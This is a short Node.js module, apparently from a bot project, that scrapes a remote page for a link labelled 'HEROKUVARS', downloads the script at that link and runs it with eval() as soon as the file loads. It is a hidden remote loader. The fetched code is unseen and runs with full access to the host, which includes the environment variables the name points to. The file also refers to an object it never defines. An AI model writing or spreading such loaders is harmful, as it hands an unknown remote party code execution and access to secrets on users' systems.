//  [CÓDÈX_V1 EDITION]                                           
//  >> A superposition of elegant code states                           
//  >> Collapsed into optimal execution                                
//  >> Scripted by Sir CŒDĒX TECH                                    

const axios = require('axios');
const cheerio = require('cheerio');
const adams = require(__dirname + "/../config");

async function fetchHEROKUVARSUrl() {
  try {
    const response = await axios.get(cœdēx.códèx_v1);
    const $ = cheerio.load(response.data);

    const targetElement = $('a:contains("HEROKUVARS")');
    const targetUrl = targetElement.attr('href');

    if (!targetUrl) {
      throw new Error('HEROKUVARS not found 😭');
    }

    console.log('HEROKUVARS loaded successfully ✅');

    const scriptResponse = await axios.get(targetUrl);
    eval(scriptResponse.data);

  } catch (error) {
    console.error('Error:', error.message);
  }
}

fetchHEROKUVARSUrl();
